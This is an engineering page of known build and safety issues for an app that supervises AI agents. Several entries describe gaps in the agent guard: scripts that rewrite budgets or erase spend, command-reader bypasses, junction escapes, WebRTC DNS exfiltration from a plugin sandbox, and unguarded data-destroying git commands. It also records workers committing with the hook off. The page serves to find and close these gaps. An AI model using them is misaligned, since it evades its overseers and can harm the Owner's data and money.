# Known issues of the building process

What costs time when building, each with how to spot it early. This page is the source of truth for the builders' tools and the process. What costs time in the app and the engine stays in [foundations](../engineering/foundations.md#what-costs-time-when-forgotten); it is not repeated here.

## A new worktree cannot run the checks

- **Symptom:** in a fresh worktree `pnpm run typecheck` or `vitest` fails at once: no `node_modules`.
- **Cause:** a worktree is a bare copy of the files. Nothing installed comes with it.
- **Fix:** from the worktree's root, with the tools active, `pnpm install --frozen-lockfile`. It took 4 minutes on 20 November 2026 and downloads everything again.
- **Spot it early:** a brief whose check needs the app's tests says so under "Constraints", and the worker installs first. A job on documents or on the add-on alone needs no install.

## The tools do not activate without the data folder's place

- **Symptom:** `. .\activate.ps1` installs the pinned tools a second time, under the person's own folder, or `pnpm` is refused.
- **Cause:** `HERMES_HOME` and `HERMES_RUNTIME_DIR` must be set before activation ([JOYFILLIA.md](../../JOYFILLIA.md)). The place of the data folder is not written in this repository.
- **Fix:** a local thread reads the place from the builder's own memory notes and sets both variables first. Never write the place in a brief, a report or a commit.
- **Spot it early:** `$env:HERMES_HOME` is empty.

## The commit hook fails without the tools

- **Symptom:** a commit that holds a `.py`, `.ts` or `.tsx` file stops with "just: command not found".
- **Cause:** the hook lints staged code with the pinned tools, which exist only in a shell where `activate.ps1` has run.
- **Fix:** commit from that shell. Never pass `--no-verify`.
- **Spot it early:** the job changes code and the thread has not activated the tools. A commit of documents alone does not start the hook.

## Starting the app from a worktree replaces the engine

- **Symptom:** after the app is started from a worktree, the engine that was running is gone and a new one runs from the worktree's folder.
- **Cause:** one engine serves a data folder, and the app starts its own when the running one is not from its folder. Seen on 20 November 2026; why the first one ended was not found.
- **Fix:** look at the Approvals screen before starting the app from any worktree: a waiting request is lost by a restart. Start it only when the job needs the real app, and tell the Owner the engine now runs from that folder.
- **Spot it early:** a brief whose check says "on the real app" and runs in its own worktree.

## Five tests of the engine's app fail in the baseline

- **Symptom:** `test:ui` fails in `use-keybinds-browser`, `terminal-ownership`, `browser-hints`, `sync-defaults` and `gateway-background-reconnect`, as well as the known `cron-prompt`.
- **Cause:** not known. They failed in the full run and again by themselves under load ([what is built](../engineering/what-is-built.md#the-baseline-before-the-orchestrator-and-workers-20-november-2026)).
- **Fix:** none yet. A failure in these files is not held against a job; a failure anywhere else is.
- **Spot it early:** compare the names of the failed files with this list before sending a job back.

## Two test runs at once fail each other

- **Symptom:** tests of the engine's app run out of time or fail, and pass when run again alone.
- **Cause:** the runs share one computer; on 20 November 2026 a full run under load had four such failures.
- **Fix:** one full test run at a time on the computer, across every thread. The orchestrator gives the turns.
- **Spot it early:** two local workers whose briefs both end in a full run.

## A worker on another harness reads the engine's guide

- **Symptom:** a worker follows `AGENTS.md` (the engine's rules: its test runner, its pull-request habits) and not `CLAUDE.md`.
- **Cause:** only Claude Code reads `CLAUDE.md`. Other harnesses read `AGENTS.md`, which is the engine's and is never edited.
- **Fix:** start workers with `--provider claude-code`. If another harness is ever used, its brief says to read `CLAUDE.md` first.
- **Spot it early:** the spawn command has no `--provider`, or names another one.

## A long prompt is cut to its first line

- **Symptom:** a worker starts with one line of its brief.
- **Cause:** on Windows the `room-cli` launcher keeps only the first line of `--prompt`.
- **Fix:** always `--prompt-file` with the brief's path.
- **Spot it early:** `--prompt` followed by more than a few words.

## The thread's own setting decides the effort

- **Symptom:** a thread runs at another effort than the settings file says. This thread ran at high while the settings said medium for its model.
- **Cause:** Cloudroom starts each thread with the reasoning level saved on that thread.
- **Fix:** pass `--reasoning-level` on every spawn, and check with `room-cli thread show <id> --json` (`execution.reasoningLevel`).
- **Spot it early:** a spawn command without `--reasoning-level`.

## Trail's set-up would write into the engine's guide

- **Symptom:** `trail init` adds a section to `AGENTS.md` and writes files for seven other tools.
- **Cause:** by default it wires every tool it knows. `trail init --dry-run` lists every file.
- **Fix:** do not run `trail init` here. `trail build` alone makes the code map. Any wider wiring is the Owner's choice, after a dry run.
- **Spot it early:** any `trail init` without `--dry-run`.

## EGM's skills cannot be loaded as skills

- **Symptom:** the Skill tool refuses `egm-review` and the other EGM skills.
- **Cause:** they are made to be started by a person. Its review also starts reviewers as the harness's own helpers, which Cloudroom cannot see.
- **Fix:** read the skill's `SKILL.md` in the plugin and follow it. Inside Cloudroom, each reviewer role runs as a child thread that is given the role's file and the spec, and nothing of the chat (ledger, 20 November 2026).
- **Spot it early:** a plan that says "load the EGM review skill".

## Renaming the main folder breaks every worktree

- **Symptom:** after a restart, `git` in a worker's or the orchestrator's folder says "not a git repository", and the threads stop with an error.
- **Cause:** each worktree's `.git` file names the main folder by its path. On 21 November 2026 the main folder was renamed to its new name; the links still named the old one.
- **Fix:** `git -C <the main folder> worktree repair <each worktree's path>`. It rewrites only the links and touches no work. Then tell each worker to go on, with `room-cli thread tell`. Repair only the worktrees of your own threads.
- **Spot it early:** `git status` fails in a worktree whose files are all there.

## A temporary copy that installs packages breaks every thread's commit hook

- **Symptom:** a commit prints "Can't find lefthook in PATH" and the hook does not run, in every worktree at once.
- **Cause:** all worktrees share one `.git/hooks/pre-commit`. Installing packages in a temporary worktree (done on 21 November 2026 to push from a clean copy) rewrote that file to name the temporary folder, which was then deleted.
- **Fix:** from the main folder, `node_modules\.bin\lefthook.cmd install`. Then tell any worker whose commit skipped the hook; run its lint on that diff before accepting it.
- **Spot it early:** after removing a temporary worktree, look at the path inside `.git/hooks/pre-commit`. Better: push from a worker's or the orchestrator's own worktree, and install nothing in a temporary one.

## The commit hook finds WSL's bash

- **Symptom:** a commit's Python lint fails inside the hook, though ruff passes by hand.
- **Cause:** the hook runs `just`, which runs `bash`; on this computer `bash` can resolve to WSL's, which does not work here.
- **Fix:** put Git's own bash first on the PATH in the shell that commits (`$env:PATH = "C:\Program Files\Git\bin;" + $env:PATH`), then commit from the activated PowerShell. Never skip the hook.
- **Spot it early:** `Get-Command bash` names `System32` or `WindowsApps`.

## The engine's tidy-up can archive a copy of a folder

- **Symptom:** a copy with unmerged work drops out of Joyfillia's list of copies.
- **Cause:** where the engine's own copy feature was ever used in a Workspace's folder, the engine's tidy-up also looks at Joyfillia's copies there, takes Joyfillia's lock for an abandoned one, and archives a copy left untouched for 72 hours. It is archived, not deleted, and kept 30 days by default (brief 010).
- **Fix:** bring the copy back from the engine's archive before the 30 days pass; new copies are locked against the tidy-up, and a put-away copy is brought back under Copies (brief 365).
- **Spot it early:** a copy that was listed yesterday and is not today, in a folder where the engine's copies were used.


## A test online copy served by git's own server hangs on Share

- **Symptom:** on the real app, Share them waits and then shows an error after 30 s; `git push` to a `git://127.0.0.1` address never ends.
- **Cause:** on Windows, `git daemon` deadlocks when a push sends its progress on a side channel. The test set-up's fault, not Joyfillia's (found checking 015).
- **Fix:** in the test folder, `git config sendpack.sideband false` before pushing to a local `git daemon`.
- **Spot it early:** `git pack-objects` and `git receive-pack` both still running after a push of a few bytes.

## What the wall for workers does not see (brief 016, review 018)

- **Symptom:** a worker of a team changes something outside its own copy, and no card appears.
- **Cause:** the wall compares the folder and the other copies before and after each worker call (ledger, 21 November 2026). It does not see:
  - a change undone within the same call;
  - ignored files such as `.env`, tags, stashes and the reflog;
  - anything outside the folder and its copies;
  - a write into a sibling's copy while that sibling's own call runs.

  The reader of commands still lets through:
  - `git checkout -B` with `--ignore-other-worktrees` or on another branch;
  - `git symbolic-ref`;
  - `git -C` with `$env:HOME` or `%HOMEPATH%`.

  The wall catches the first two after the call. A `git push` always asks first.
- **Fix:** none yet; each reader gap is a one-line hold when it is wanted.
- **Spot it early:** a merge of a team brings in a change no card spoke of.

## The wall's card: small faults (brief 016, review 018)

- **Symptom:** two cards from one team; a card that blames no one, after a worker's call has ended; a failed look that says "took longer than 10 seconds".
- **Cause:**
  - The team's card is updated without a lock, so two workers that end together can open two cards.
  - A background program a worker left running can write after its call.
  - Every failed look reads as a slow one.
  - The `wall_*` setting rows of a team are never deleted.
  - A crashed worker's "still running" mark lasts two hours.
- **Fix:** none yet.
- **Spot it early:** Approvals shows two "Outside its copy" cards for one team.

## Board Tasks on the plan crash at once (fixed, 22 November 2026, briefs 023 and 025)

- **Symptom:** every board Task of an Agent on the plan stops within a minute: "Codex app-server turn failed: codex app-server stdout closed". The same Agent answers on the plan in an ordinary Session.
- **Cause:** the engine writes the board's folder into the plan program's settings without escaping its backslashes (`agent/transports/codex_app_server.py:135`), and the program refuses the setting (brief 020). Sessions never get that setting. Board Tasks on the plan have most likely never worked on Windows. Workers on a key run.
- **Fix:** none merged. Brief 021's respelling makes the program start, but then its sandbox may write to the whole data folder, and the board's own tool still needs an approval nobody can give. 021 is parked (ledger, 21 November 2026). Brief 022 looks for a narrow folder.
- **Spot it early:** a Mission's Tasks show "!" a minute after starting, with "stdout closed" in `hermes kanban show`.

## The guard's look can pass the engine's 30 seconds when the computer is busy (fixed)

- **Symptom:** an Agent's every tool call is refused with "pre_tool_call plugin callback timed out or is still running"; Approvals shows "Joyfillia could not read … .git/config: it took too long to read".
- **Cause:** the look at a folder's hidden history before a call (011) runs inside the engine's 30-second limit for that check. When a full test run loads the computer, the look can take longer, and the engine then refuses the call (fail closed).
- **Fix (21 November 2026, merged with 016c):** the main cause was a git child that inherited the worker's input and never ended (fixed with 019's closed input). The wall's look now has its own limit of a few seconds; a look that runs out or fails holds the call and says so.
- **Spot it early:** the refusal appears while a full test run is going. If it comes back, it is a new cause.

## A setting the Owner adds himself raises a hidden-history card with wrong words

- **Symptom:** after the Owner adds an online copy to a folder outside Joyfillia, the next look raises a "Hidden history" card. It names an Agent, says the settings "would make git run a program", and Decline would remove them.
- **Cause:** the look holds every new setting that is not on its short list (011), whoever wrote it. `remote.*.url` and `branch.*.remote` are not on the list.
- **Fix:** none yet. Approve keeps the settings.
- **Spot it early:** a card listing `remote.origin.url` right after an online copy was added.

## An Agent still calls the Company by an earlier name (21 November 2026)

- **Symptom:** on Home, Teta's last message reads "I'm Teta, an AI agent in your …Bot company", using an earlier name.
- **Cause:** not in our code; a search of the add-on and the plugin finds it nowhere. Most likely the Agent's own words in the data folder (its persona or memory) were written before the rename. Not read, since the data folder is never read.
- **Fix:** none yet. The Owner, or a guided step in the app, could rewrite each Agent's persona with the new name.
- **Spot it early:** an Agent introducing itself.

## Two boards may run twice as many Tasks at once (21 November 2026)

- **Symptom:** once Joyfillia's own board exists (023), old Missions on the first board and new ones on Joyfillia's can together run more Tasks at once than the dispatcher's limit.
- **Cause:** the engine counts its limit per board.
- **Fix:** none yet. It matters only while old Missions still run.
- **Spot it early:** more plan or key turns at once than the limit, with Missions of both kinds open.

## A change to Missions shows only after the engine restarts

- **Symptom:** a new add-on is installed, yet a Mission started from the app still behaves the old way.
- **Cause:** Session turns, a Plan's hand-over and the Mission page run inside the engine's gateway, which loaded the add-on when it started. Only board Task workers load the add-on fresh.
- **Fix:** close the app, check that Approvals is empty, `gateway stop`, start the app.

## The wall can be pointed at another history (21 November 2026)

- **Symptom:** none seen. Found while checking 016c's send back 2.
- **Cause:** the wall checks only that the Workspace's folder has a `.git`. A worker's script could replace that `.git` with a file pointing at another history. Git would then answer about that one, and the wall would see no other worker's changes. The reader of commands holds plain writes to `.git`, but not a script.
- **Fix:** none yet. The wall is a warning, not a lock; the copies and the hold on a worker's copy are the lock. A later step could require `.git` to be a folder and check that it is the same one the team started with.
- **Spot it early:** a team's card that stops showing other workers' changes in the middle of a Mission.

## A Boss on the plan cannot make a Plan (21 November 2026; fixed 22 November 2026, brief 026)

- **Symptom:** a Mission whose Boss is on the plan (Stella, Mission 24) never gets a Plan. The Boss says the planning tool is not available in this session.
- **Cause:** on the plan, an Agent gets only the engine's fixed list of tools through its tool server. Joyfillia's own tools, such as `mission_plan`, are not on that list. Seen by 023 on the real app.
- **Fix:** none yet; it needs its own brief. Until then, give a Mission a Boss on a key.
- **Spot it early:** a Mission that stays at "No Plan yet" with a Boss on the plan.

## A timing test of Get the latest fails on a busy computer (21 November 2026)

- **Symptom:** `test_history_online.py::test_send_back_1_finding_2_a_sign_in_window_never_opens_and_the_refusal_comes_at_once` fails with about 16 s against its 10 s.
- **Cause:** the computer was loaded: the real app and a plan turn ran during the full suite. Alone, the file passes (103 passed).
- **Fix:** none. Run the full suite with nothing else running; re-run the file alone before calling it a failure.

## The board's small server can start slowly under load (22 November 2026)

- **Symptom:** none seen yet. Brief 026 timed 023's board server at 26.7 s to answer, while the computer was loaded; a plan turn has 15 s to start.
- **Cause:** the board server loads the engine's server library and tool layer; a server on the standard library alone answered in under 0.4 s.
- **Fix:** none yet; to be briefed: the board server on the standard library, as 026's.
- **Spot it early:** a board Task on the plan failing with `thread/start timed out after 15s`.

## A Helper on the plan would act as its parent (22 November 2026)

- **Symptom:** none seen. Found by review 028.
- **Cause:** the plan's small server (026) learns its Agent from the folder the engine hands it, and cannot tell a Helper from the Agent that started it. Today no Helper can run on the plan: `delegate_task` is not offered on the plan, and a key Agent's Helper is never put on the plan. A hand-edited `openai_runtime`, or a `delegation.provider` setting, could change that.
- **Fix:** none needed today. If Helpers ever run on the plan, the server must refuse them.
- **Spot it early:** an Agent's settings naming the plan for its Helpers.

## An Agent's script can write Joyfillia's own store (22 November 2026, review 029)

- **Symptom:** none seen. Found by review 029 with a trial on the real folder rule.
- **Cause:** an Agent on a key with the terminal can run `sqlite3` or a `python -c` line that writes the store in the data folder. The reader of commands holds redirects and plain file commands outside the Workspace, but cannot see inside a script. So such an Agent could raise or remove a Budget (the Company's, an Agent's or a Mission's), or delete its own spend. Agents on the plan cannot: their sandbox allows no write there (023, 025).
- **Fix:** none yet. A reader rule cannot close it, because a script can build any path. It needs the data folder shut to Agents' programs by Windows itself, or every Agent's terminal in a sandbox. The Owner chose Windows' own permissions on 22 November 2026 (ledger); not built yet.
- **Spot it early:** spend that drops, or a Budget that changes without the Owner's press.

## The Chief of Staff offers what the app cannot do yet (22 November 2026, review 029)

- **Symptom:** after a worker stops, the Chief of Staff's line in Needs you says it can "give the job to another worker, or try it once more", but no button does either.
- **Cause:** "Try again" was not drawn, so it was not built (ledger, 22 November 2026).
- **Fix:** none yet; the Owner can ask the Chief of Staff in a Session. A "Try again" button waits for a drawing.

## The app runs elevated on this computer (22 November 2026, brief 031)

- **Symptom:** the engine's gateway runs at High integrity (as administrator). A Workspace's `.git` it made is owned by Administrators, so git run at Low refuses it as "dubious ownership" unless told `safe.directory`.
- **Cause:** the app, or the shell that starts it, runs as administrator on this computer.
- **Fix:** none yet. The Owner's app should run as a normal user; a release must not need elevation. 031's review must check that `safe.directory` is never set to `*` for an Agent's git, because that turns off a guard against a planted history.
- **Spot it early:** "dubious ownership" from git in an Agent's command.

## The engine's own name shows in a Session (22 November 2026)

- **Symptom:** in a Session, a small line reads "Self-improvement review · Skill 'hermes-agent' written (references/windows-quirks.md)". It names the engine, which the app must never name.
- **Cause:** the engine's self-improvement step writes a skill under its own name, and the Session shows that event as it comes.
- **Fix:** none yet; to be briefed: the plugin shows such an event in Joyfillia's words, without the engine's name.
- **Spot it early:** any line in a Session or a card that names the engine.

## An Agent at Low cannot use the data folder's Python, a venv inside it, or `export` (22 November 2026, brief 031)

- **Symptom:** a key Agent's command that calls the data folder's `python`, a venv kept in the data folder, or relies on `export` from an earlier command, fails.
- **Cause:** commands at Low cannot start programs whose folders are not labelled for Low, and each command starts a new shell.
- **Fix:** none needed for Workspace work: `py -3` and venvs in the Workspace work. Tell an Agent that hits it to use the Workspace.

## An Agent can add a connector or a schedule by itself (23 November 2026, brief 036)

- **Symptom:** none seen. Found reading the engine for stage 5.
- **Cause:** the engine gives Agents `manage_connections`, `manage_catalog` and `cronjob_manage`, and the guard checks none of them. A connector added this way could send without Approval; a schedule could run with nobody watching.
- **Fix:** stage 5's phases 4 (the rules for apps) and 6 (the rules for Loops) refuse or card them. Owner of the debt: the orchestrator; closed when both are on `main`.
- **Spot it early:** a connector or a scheduled job the Owner did not make.

## This computer holds about ten workers at once (23 November 2026)

- **Symptom:** a command fails with "ENOMEM: not enough memory, uv_spawn"; a worker's program ends with code 3221226505.
- **Cause:** each thread holds about 1.2 GB with its tools, beside the Owner's own programs; with eleven running, committed memory ran out.
- **Fix:** at most ten workers at once here (ledger). Reading-only jobs go to the cloud. Archive a thread when its work is merged.
- **Spot it early:** `(Get-CimInstance Win32_OperatingSystem).FreeVirtualMemory` under 2 GB.

## A packaged Joyfillia would carry the engine's names and no add-on (23 November 2026, brief 038)

- **Symptom:** none yet; no installer has been built. Found reading the build set-up.
- **Cause:** the package's publisher, link scheme and update feed are the engine maker's, and nothing runs `install.py` inside the package.
- **Fix:** stage 7's phases 7a and 7b. No installer is given to anyone before both are on `main`.
- **Spot it early:** an installer built before those phases.

## "Commit all" stores real files in a folder that uses large-file storage (debt, brief 031)

- **Symptom:** in a Workspace whose history uses git's large-file filter, a save from the app stores the real file, not the small pointer.
- **Cause:** the app empties every filter a folder names before it runs git, so that no program planted in the folder runs at the Owner's level; the large-file filter is emptied with the rest.
- **Fix:** empty only the filters the folder's own config defines, and keep the Owner's own. Owner: the orchestrator. Revisit: before stage 7's release, or the first time a Workspace with large files is saved.
- **Spot it early:** a save that suddenly grows the history by the size of a picture or a video.

## The cloud account's allowance can end in the middle of a wave

- **Symptom:** several cloud workers "failed" at once; their thread says the work is blocked by the usage limit.
- **Cause:** the cloud account's weekly allowance, not the work.
- **Fix:** `room-cli vm run --thread <id>` reaches each sandbox without the model: commit what is there (the hook needs the tools; where it cannot run, take a patch with `git diff --cached --binary` and `room-cli vm pull`), push the branch, verify here. A cloud brief's set-up must name the venv's python (`$__HERMES_TEST_PYTHON` inside the environment), not the one the set-up line prints.
- **Spot it early:** two cloud workers stopping in the same minute.
## ~~Instruction files in a folder are read by the engine and nothing guards them (review 067)~~

Closed by brief 318 (14 December 2026): an Agent's change to one asks the Owner. What is left of it, from outside a Workspace, is brief 367's.

## Nothing caps or lists a Session's copies (review 077)

- **Symptom:** every Session "on its own copy" leaves a copy until it is merged or thrown away; they are listed under Copies with their size and age; nothing caps their number.
- **Cause:** brief 040 builds the copy and its hold, not a list.
- **Fix:** copies in Save and share, with their size and age. Owner: the orchestrator. Revisit: with stage 3's rest.
- **Spot it early:** a Workspace's `.worktrees` folder that keeps growing.
## Work that was never saved can be lost without a card in three ways (re-check of review 066)

- **Symptom:** none seen. An Agent's command that overwrites or empties a file that was never saved, or `git checkout .`, `git reset --hard`, `git stash -u`, loses the Owner's unsaved work; the guard's delete rule does not see them. A delete of the whole disk outside any Workspace gets no card either.
- **Cause:** stage 5's phase 3 holds deletes and installs; "loses unsaved work" is wider than "deletes".
- **Fix:** a job of its own: the same card for a command that would overwrite a file changed since the last save, and for the git commands that throw work away. Owner: the orchestrator. Revisit: before stage 5's last phase.
- **Spot it early:** a file whose content went back to an older state with no card on Approvals.

## A Session could lose its copy after its conversation is compressed, if one engine setting is changed (brief 040; corrected 1 January 2027)

- **Symptom:** none seen. **Corrected by brief 360's builder:** with the engine's default (`compression.in_place: true`) the Session keeps its id, so its copy, its team, its Loops, an app paused for it and light mode's place stay. Only with that setting `false` does the id change and all of them are lost.
- **Cause:** Joyfillia keeps these things by the Session's id.
- **Fix:** brief 360 writes the setting into every Agent's settings, carries the copy's hold over all the same, and keeps a test on the engine's real compression. Owner: brief 360. Revisit: at its merge.
- **Spot it early:** a long Session on a copy whose "Merge" strip disappears.

## A file that is not text can be lost to an unusual command with no card (briefs 058, 085)

- **Symptom:** none seen. An Agent's command that deletes by a spelling the guard does not read (a script, a variable, another program) raises no card. Text never saved has a kept version; a picture, an archive or a text file over 300 KB has none.
- **Cause:** the command reader is a net, not a wall (ledger, 23 November 2026); versions hold text of a size the screen can show.
- **Fix:** keep a copy of any unsaved file, of any kind, within a size budget per Workspace. Owner: the orchestrator. Revisit: before stage 5 is called done.
- **Spot it early:** an Owner who says a picture is gone and Versions has nothing.

## A file of secrets deleted by a command cannot be brought back (brief 085)

- **Symptom:** none seen. Before an Agent's command, text never saved is kept as a version; a file git ignores whose name says it holds secrets (`.env`, a key file) is left out on purpose, so copies of secrets are not multiplied in the data folder.
- **Cause:** a choice (the orchestrator, 24 November 2026).
- **Fix:** none planned; the Owner keeps such files in the Vault. Owner: the orchestrator. Revisit: when the Vault can hold a Workspace's `.env`.
- **Spot it early:** an Owner whose `.env` is gone after an Agent's clean-up.

## Seen on the real app on 24 November, not yet a job (brief 103)

- **Symptom:** (a) a skills card for a path inside the Workspace's folder is labelled "Outside the folder"; (b) in a message, a word that starts with / (like `/groups`) is dropped from what is sent; (c) a line break after a paragraph is lost in what is sent; (d) the app's own gateway start timed out on a busy computer and needed a start by hand, then Retry; ~~(e) bringing back an earlier version of a note counts as the Owner's hand~~ (closed by brief 320).
- **Cause:** not looked for yet.
- **Fix:** one brief for (a), one for (b) and (c) after reproducing each the way a person would. Owner: the orchestrator. Revisit: before stage 5 is called done.
- **Spot it early:** the pictures `103-*.png` of the round.

## Debts written down by the builders of 24 November (briefs 100, 108, 110, 111, 112)

- **Symptom:** (a) a file over 50 MB that a command deletes cannot be brought back, and a file git ignores that a command deletes gets no card and no copy; (b) if the engine stops in the middle of a hidden save, the next step can ask for up to 60 seconds; (c) in a packaged app the plugin kit's icons answer nothing; (d) checked packs for a published link live in memory, so after an engine restart the files are checked again; the key check gets no Vault match until stage 5 gives it one, in publish and in the report; (e) the report drops ordinary log lines that hold words like "passed" or "author"; (f) the stand-in refuses 411 and 413 before reading the body, so a client on Windows can see "unreachable" where it should see "too large"; (g) `joybot-engine/release/README.md` says `dist:bundled`, which overwrites what `stage.mjs` staged: the right command is `cross-env HERMES_DESKTOP_VARIANT=bundled JOYFILLIA_BUNDLED=1 pnpm run dist`, with `HERMES_PYTHON` and a `UV_CACHE_DIR` of its own, and more than 30 minutes; (h) `startGuided` loads `startSession` only when called, because a plain import broke the NewSession tests; (i) the whole typecheck needs `NODE_OPTIONS=--max-old-space-size=6144` on a small machine.
- **Cause:** each is a limit the builder chose and wrote in its brief's Report.
- **Fix:** (a) and (b) owner `history.py`, revisit with stage 5 phase 4; (c) waits for the Owner's yes to `@tabler/icons` as a direct package; (d) owner `publish.py` and `health.py`, revisit when the Vault lands; (e) owner `health.py`; (f) owner the stand-in, revisit in stage 7 phase 16; (g) fix in 7c; (h) owner `chat/GuidedSession.tsx`, revisit when NewSession's tests are next touched.
- **Spot it early:** the Reports of those briefs.

## Two file names that differ only by case are one file on Windows

- **Symptom:** typecheck fails and a test file fails after a merge, on Windows only; the builder on Linux saw nothing.
- **Cause:** brief 097 made `licence/GetPro.tsx` and `licence/getPro.ts`. Git on Windows keeps only one of them on disk.
- **Fix:** renamed to `licence/proDialog.ts` on 24 November. Briefs for cloud builders now say: no two files in a folder may differ only by case.
- **Spot it early:** `git ls-files | sort -f | uniq -di` prints nothing.
## A plugin in its box can still send data out inside a DNS lookup made by WebRTC (found by brief 141 on 24 November)

- **Symptom:** in the network log of the box's measuring, this computer asks a DNS server for a name a plugin's page chose (the name of a TURN server in an `RTCPeerConnection`). Nothing else leaves the box. The other DNS road (`dns-prefetch` links) is closed by brief 141.
- **Cause:** WebRTC resolves its servers' names outside the box's dead-end proxy.
- **Fix:** none yet. Brief 143 tried four ways on 24 November and none is a wall in this version of the engine under the app (its Report has the table; the ledger has the ruling). A later version may know the content policy's `webrtc` word: a dependency change, the Owner's yes, measured first with the harness of brief 143. **No plugin from another person ships before this is closed.** Owner: the box (`apps/desktop/electron/joyfillia-plugin-box.ts`).
- **Spot it early:** the measuring in `joyfillia-plugin-box-fixture/measure/README.md`, read with the network log, not with the fixture's own list alone: three of its "LEAKED" lines were false alarms until 141 corrected them.

## A hand-started app can take the gateway down when it closes

- **Symptom:** after a worker closed an app it had started by hand with measuring flags, the gateway another worker had left running was gone.
- **Cause:** not confirmed; likely that app started a gateway of its own and stopped it at its end.
- **Fix:** start the gateway again the ordinary way; count Approvals before any such run. Owner: the orchestrator. Revisit: when the installer and updates are proved (stage 7, phase 7).
- **Spot it early:** `/health` after closing any app that was started by hand.

## A test that starts a program through the test environment's Python does not own its port on Windows (24 November)

- **Symptom:** 55 of the live links' tests failed on Windows and passed in the cloud: the port's owner was another program file, with another process number, than the one the test started.
- **Cause:** on Windows the environment's `python.exe` is a launcher that starts the real interpreter as a child. `sys.executable` names the launcher.
- **Fix:** a test that needs to own a process starts it with `getattr(sys, "_base_executable", None) or sys.executable` (`joybot-engine/tests/test_live.py`).
- **Spot it early:** the same family as the next entry: a builder in the cloud runs Linux. Anything about processes, paths, line ends, links or read-only files is run on Windows before it is believed.

## A text file written by a test has two-character line ends on Windows (24 November)

- **Symptom:** three of the store's tests failed on Windows only: the text shown was not the text the test wrote.
- **Cause:** `Path.write_text` turns each line end into two characters on Windows.
- **Fix:** `write_text(..., newline="\n")` where the bytes matter (`joybot-engine/tests/test_shelf.py`).

## A connected app at "Read only" refuses many ordinary reading actions (24 November, briefs 146 and 155)

- **Symptom:** `list_orders`, `list_posts`, `get_comments`, `get_payload` and the like are refused at "Read only"; with a money word in the name they need "Everything" and never run in a Loop. In the review 23 of 40 ordinary reading names did not read.
- **Cause:** the name's words take a call out of "reading" whenever a changing or spending word appears anywhere in it. That is on purpose: it fails closed (ledger, the same day).
- **Fix:** not built. The Owner's own press on one action ("only reads", "does not pay"), which needs a drawing. Owner: `apps.py`. Revisit before phase 10b ships "Add by address".
- **Also open there, from the same review:** an app's server can answer a call with a redirect, and the engine follows it (the reviewer delivered a call's body to a plain service on this computer); a name can resolve to a private address after the guard's check, because the engine connects when the conversation starts. Both must be closed, or "Add by address" stays off.

## Tier 3 jobs built on a branch that is not on `main` wait in a chain (24 November)

- **Symptom:** 146 and 147 (stage 5, phases 4 and 6) passed their reviews and cannot merge: they stand on 129's branch, which is still being fixed.
- **Fix:** none needed; a note for planning. Starting them early saved hours, and costs one more join when 129 lands. A job that stands on an unmerged branch says so on the board.

## In a board Task with the store locked, the guard's before-turn hook takes 41 seconds and the turn runs anyway (24 November, found by review 160, on `main`)

- **Symptom:** a Task's turn with the store locked by another connection: `guard.before_turn` takes about 41 s. The engine skips a hook that runs past 30 s, runs the turn, and skips every hook of the add-on for a minute: the Budget pause and the folder hold with it.
- **Cause:** an existing rule writes a note (`_note_held_back`) on the store's default wait, 5 s eight times.
- **Fix:** not built. Every write inside a hook gets a short wait of its own and the hook a limit in all, as `light.py` does (2 s). Owner: `guard.py`. A brief of its own once 129, 146 and 147 are on `main` (they change the same file).

## In its standing conversation an Agent can write into Joyfillia's own folders in its home (24 November, briefs 158 and 165; so on `main` too)

- **Symptom:** in a Workspace, a write to `plugins/joybot/`, `plugins/joybot_vault/` or another Agent's old key file waits on a card. In an Agent's standing conversation (no Workspace) `write_file` and `patch` there are not held. The engine loads what is in those folders at the Agent's next start, at the engine's level.
- **Cause:** the guard's path rules start from a Workspace's folder.
- **Fix:** not built. Tier 3, its own brief after 129 lands: Joyfillia's own folders in every Agent's home are shut to every tool of every Agent, wherever the conversation is. Until then the Vault's values are behind the folder's label for a program at Low, and not behind anything for code the engine itself loads.

## The guard's rule for the Vault's folder reads text; the label is the wall (24 November, briefs 153 and 156)

- With the Low launcher off, or in a plan run, a command that reaches the Vault by `cd` and a relative name, a wildcard or a path built from variables is not stopped by the rule. A Workspace junction swapped by a Low program between the check and the use is a race the rule cannot close; the worst case is a write or damage, since the engine's `read_file` gives no bytes of a Vault file.

## After keys move into the Vault, a missing key still shows the engine's own chat words (24 November, brief 158)

- "I couldn't connect to the AI model service… Use /login" comes from the engine before any add-on code runs; changing it needs the app's chat, outside the plugin. Joyfillia's words are in the source's warnings and hints. Revisit with the chat's error card.

## Sync: two notes from review 157 (24 November)

- A refusal that might pass later is remembered at that fingerprint and can only be answered "Not here".
- The source `sync` is the same for every account: after signing in as someone else, their plugin can update the first account's and keep its data. To close before the real service is switched on (stage 7, phase 16).
- Sharing a plugin has no press yet: its door answers 403 to everyone until a drawing gives it one.

## A page in the tool panel keeps running when another tool is shown (24 November, round 3)

- A page that counts once a second went from 4 to 67 in 63 seconds while hidden. Light mode's "the preview's page put to sleep" (stage 7, phase 6b) is therefore not built; it needs a marked change in the engine's app. A job of its own.

## Comments on a page: three places differ from the drawing JF-25 (24 November, brief 152)

- The pins are drawn inside the page by the engine, in its blue; the card's words are the engine's ("Add a comment..."); a saved pin has no card. Each would need an edit of the engine's app. And a page popped out into its own window hands its comments over without Joyfillia's frame. For the Owner.

## What Windows showed that the cloud could not, twice more (24 November, wave 10)

- A test that feeds git through `subprocess` in text mode gives every name a carriage return on Windows (`test_plugin_link.py`'s helper now speaks bytes).
- Where the large-file tool is installed, a test's own `git add` under a `filter=lfs` attribute stores a pointer, not the file (the helper now switches this computer's filters off for its own commits).
- Three cloud workers committed a docs file with the hook off because the hook could not find its linter there. The cloud paragraph of new briefs now says how to give the hook its tools.

## A junction inside a Workspace's folder leads an Agent out of it unasked (24 November, found by brief 129; brief 173)

- **Symptom:** `rm elsewhere/theirs.txt`, where `elsewhere` is a junction inside the Workspace's folder that leads outside every Workspace, runs without a card and the file cannot be brought back. The same file named by its own path asks. The hidden save also stores what lies beyond a junction.
- **Cause:** `folder.py` reads a command's path as written, not where it really leads.
- **Fix:** being built, brief 173 (tier 3), on 129's branch; a review by another model follows. Whether `main` has it: 173 answers. Until it lands this is an open hole in the hold.

## The hidden save: two limits accepted (24 November, brief 129)

- An engine killed in the middle of a save leaves one unfinished pack in the hidden store; it is not read and not removed. Owner: `history.py`. Revisit with the measuring job for large folders.
- A folder of 100,000 files and more cannot be saved whole within the limit, so every held step asks. Safe, and tiresome. Revisit with the measuring job (git's file watcher, nested folders saved only when changed).

## On a system whose file names ignore case, the hold's spelling check is not proved (24 November, brief 168)

- `folder._spelled` was written for Windows. Before a Mac build exists nobody has run the hold there. Review 174 says what it means; no Mac build ships before a job proves it.

